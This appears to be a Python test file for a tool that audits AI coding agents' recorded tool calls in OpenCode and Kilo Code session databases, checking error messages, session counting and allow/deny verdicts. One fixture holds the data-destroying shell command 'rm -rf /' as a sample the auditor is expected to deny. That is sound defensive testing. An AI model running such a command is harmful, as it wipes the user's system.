    def test_opencode_sqlite_errors_say_what_they_are(self):
        db = self._opencode_db()
        code, _, err = _run(str(db.parent), "--agent", "opencode")
        self.assertEqual(code, 0, err)
        locker = sqlite3.connect(db, isolation_level=None)
        self.addCleanup(locker.close)
        locker.execute("PRAGMA locking_mode=EXCLUSIVE")
        locker.execute("BEGIN EXCLUSIVE")
        code, _, err = _run(str(db.parent), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("database is locked; try again", err)
        self.assertNotIn("not an OpenCode database", err)
        locker.execute("ROLLBACK")
        locker.close()
        only_part = self.root / "only-part"
        only_part.mkdir()
        con = sqlite3.connect(only_part / "opencode.db")
        con.execute("CREATE TABLE part (id text)")
        con.execute("CREATE VIEW session AS SELECT 1 AS id, NULL AS parent_id")   # a view, not a table
        con.commit()
        con.close()
        code, _, err = _run(str(only_part), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("not an OpenCode database", err)
        part_view = self.root / "part-view"
        part_view.mkdir()
        con = sqlite3.connect(part_view / "opencode.db")
        con.execute("CREATE TABLE session (id text, parent_id text)")
        con.execute("CREATE VIEW part AS SELECT 'p' AS id, 's' AS session_id, 1 AS time_created, '{}' AS data")
        con.commit()
        con.close()
        code, _, err = _run(str(part_view), "--agent", "opencode")   # refused before any row is read
        self.assertEqual(code, 2)
        self.assertIn("not an OpenCode database", err)
        no_table = self.root / "no-table"
        no_table.mkdir()
        con = sqlite3.connect(no_table / "opencode.db")
        con.execute("CREATE TABLE other (x)")
        con.commit()
        con.close()
        code, _, err = _run(str(no_table), "--agent", "opencode")
        self.assertEqual(code, 2)
        self.assertIn("not an OpenCode database", err)

    @unittest.skipIf(os.name == "nt" or (hasattr(os, "geteuid") and os.geteuid() == 0), "mode 000 needs a non-root POSIX user")
    def test_opencode_folder_that_cant_be_listed_is_unreadable_by_default_and_an_error_as_a_root(self):
        home = self.root / "home"
        folder = home / ".local" / "share" / "opencode"
        folder.mkdir(parents=True)
        _write_jsonl(home / ".claude" / "projects" / "p" / "s1.jsonl",
                     [{"type": "assistant", "timestamp": "2026-11-10T14:02:11Z", "message": {"content": [
                         {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "ls"}}]}}])
        folder.chmod(0)
        try:
            with mock.patch.dict(os.environ, _home(home)):
                os.environ.pop("XDG_DATA_HOME", None)
                os.environ.pop("CLAUDE_CONFIG_DIR", None)
                code, out, err = _run("--json")
                self.assertEqual(code, 0, err)
                report = json.loads(out)
                self.assertEqual(report["agents"]["claude"]["calls"], 1)
                self.assertIn("cannot list", report["unreadable"][0]["error"])
                code, _, err = _run(str(folder), "--agent", "opencode")
                self.assertEqual(code, 2)
                self.assertIn("cannot list", err)
        finally:
            folder.chmod(0o755)

    def test_opencode_parent_cycle_ends_and_counts_each_call_once(self):
        db = self._opencode_db(extra=[("prt_c", "ses_a", 1, self._oc_part("bash", {"command": "echo c"}, "c"))])
        con = sqlite3.connect(db)
        con.execute("INSERT INTO session VALUES ('ses_a', 'ses_b', 'd', 'd', '1', 'x', 1, 1)")
        con.execute("INSERT INTO session VALUES ('ses_b', 'ses_a', 'd', 'd', '1', 'x', 1, 1)")
        con.commit()
        con.close()
        report = audit.audit(str(db.parent), agent="opencode", show=True)
        mine = [c for c in report["calls"] if "echo c" in c["text"]]
        self.assertEqual(len(mine), 1)
        self.assertIn(mine[0]["session"], {"ses_a", "ses_b"})

    def _kilo_db(self, folder: Path | None = None, name: str = "kilo.db", sessions=(), parts=()) -> Path:
        """A database with the columns of Kilo Code's session and part tables (from @kilocode/cli 7.8.40 / 7.8.43)."""
        folder = folder or self.root / "kilo"
        folder.mkdir(parents=True, exist_ok=True)
        con = sqlite3.connect(folder / name)
        con.execute("CREATE TABLE session (id text PRIMARY KEY, project_id text NOT NULL, parent_id text, "
                    "slug text NOT NULL, directory text NOT NULL, title text NOT NULL, version text NOT NULL, "
                    "time_created integer NOT NULL, time_updated integer NOT NULL)")
        con.execute("CREATE TABLE part (id text PRIMARY KEY, message_id text NOT NULL, session_id text NOT NULL, "
                    "time_created integer NOT NULL, time_updated integer NOT NULL, data text NOT NULL)")
        for sid, parent_id in sessions:
            con.execute("INSERT INTO session VALUES (?, 'proj_1', ?, 's', '/w', 't', '7.8.43', 1, 1)", (sid, parent_id))
        for pid, session, at, data in parts:
            con.execute("INSERT INTO part VALUES (?, 'msg_1', ?, ?, ?, ?)", (pid, session, at, at, data))
        con.commit()
        con.close()
        return folder / name

    def test_kilo_database_session_tool_calls_are_read_with_session_tool_and_args(self):
        db = self._kilo_db(
            sessions=[("ses_k1", None)],
            parts=[
                ("prt_1", "ses_k1", 1794965800000, self._oc_part("bash", {"command": "rm -rf /"}, "c1",
                                                                  start=1794965800100)),
                ("prt_2", "ses_k1", 1794965801000, self._oc_part("read", {"filePath": "/tmp/a.txt"}, "c2",
                                                                  start=1794965801100)),
            ],
        )
        report = audit.audit(str(db.parent), agent="kilo", show=True)
        self.assertEqual(len(report["calls"]), 2)
        self.assertEqual([(c["agent"], c["session"], c["tool"], c["verdict"]) for c in report["calls"]],
                         [("kilo", "ses_k1", "Bash", "deny"), ("kilo", "ses_k1", "Read", "allow")])
        self.assertIn("rm -rf /", report["calls"][0]["text"])
        self.assertIn("/tmp/a.txt", report["calls"][1]["text"])
        self.assertEqual(report["agents"], {"kilo": {"folder": str(db.parent), "calls": 2, "sessions": 1}})

    def test_kilo_subagent_counts_under_root_and_forked_call_counts_once(self):
        shared = self._oc_part("bash", {"command": "echo shared"}, "k_shared", start=1794965800000)
        sub_call = self._oc_part("read", {"filePath": "/tmp/sub.txt"}, "k_sub", start=1794965801000)
        db = self._kilo_db(
            sessions=[("ses_root", None), ("ses_child", "ses_root"), ("ses_fork", None)],
            parts=[
                ("prt_1", "ses_root", 1794965800000, shared),
                ("prt_2", "ses_child", 1794965801000, sub_call),
                ("prt_3", "ses_fork", 1794965802000, shared),
            ],
        )
        report = audit.audit(str(db.parent), agent="kilo", show=True)
        self.assertEqual([(c["session"], c["tool"]) for c in report["calls"]],
                         [("ses_root", "Bash"), ("ses_root", "Read")])
        self.assertEqual(report["agents"]["kilo"], {"folder": str(db.parent), "calls": 2, "sessions": 1})

    def test_kilo_folder_without_database_is_unreadable_by_default_and_error_as_root(self):
        home = self.root / "home"
        kilo_dir = home / ".local" / "share" / "kilo"
        (kilo_dir / "log").mkdir(parents=True)
        _write_jsonl(home / ".claude" / "projects" / "p" / "s1.jsonl",
                     [{"type": "assistant", "timestamp": "2026-11-10T14:02:11Z", "message": {"content": [
                         {"type": "tool_use", "id": "t1", "name": "Bash", "input": {"command": "ls"}}]}}])
        with mock.patch.dict(os.environ, _home(home)):
            os.environ.pop("XDG_DATA_HOME", None)
            os.environ.pop("CLAUDE_CONFIG_DIR", None)
            self.assertEqual(audit.kilo_root(), os.path.join(str(home), ".local", "share", "kilo"))
            code, out, err = _run("--json")
            self.assertEqual(code, 0, err)
            report = json.loads(out)
            self.assertEqual(report["agents"]["claude"]["calls"], 1)
            self.assertEqual([u["path"] for u in report["unreadable"]], [str(kilo_dir)])
            self.assertIn("kilo.db", report["unreadable"][0]["error"])
            code, _, err = _run(str(kilo_dir), "--agent", "kilo")
            self.assertEqual(code, 2)
            self.assertIn("kilo.db", err)
            with mock.patch.dict(os.environ, {"XDG_DATA_HOME": str(self.root / "xdg")}):
                self.assertEqual(audit.kilo_root(), str(self.root / "xdg" / "kilo"))

    def test_kilo_batch_and_notebook_execute_are_denied_as_hook_blocked(self):
        db = self._kilo_db(
            sessions=[("ses_k1", None)],
            parts=[
                ("prt_b", "ses_k1", 1794965800000, self._oc_part("batch", {"tool_calls": []}, "cb")),
                ("prt_n", "ses_k1", 1794965800100, self._oc_part("notebook_execute", {"cell": "1+1"}, "cn")),
            ],
        )
        report = audit.audit(str(db.parent), agent="kilo")
        self.assertEqual([(c["verdict"], c["rule_ids"]) for c in report["calls"]],
                         [("deny", ["TK-HOOK-BLOCKED"]), ("deny", ["TK-HOOK-BLOCKED"])])

    def test_agent_kilo_without_root_needs_root_or_calls_while_unknown_reader_says_no_reader(self):
        code, _, err = _run("--agent", "kilo")
        self.assertEqual(code, 2)
        self.assertNotIn("no reader for kilo's sessions yet", err)
        self.assertIn("--agent kilo needs a ROOT or --calls FILE", err)
        code, _, err = _run("--agent", "goose")
        self.assertEqual(code, 2)
        self.assertIn("no reader for goose's sessions yet", err)


if __name__ == "__main__":
    unittest.main()
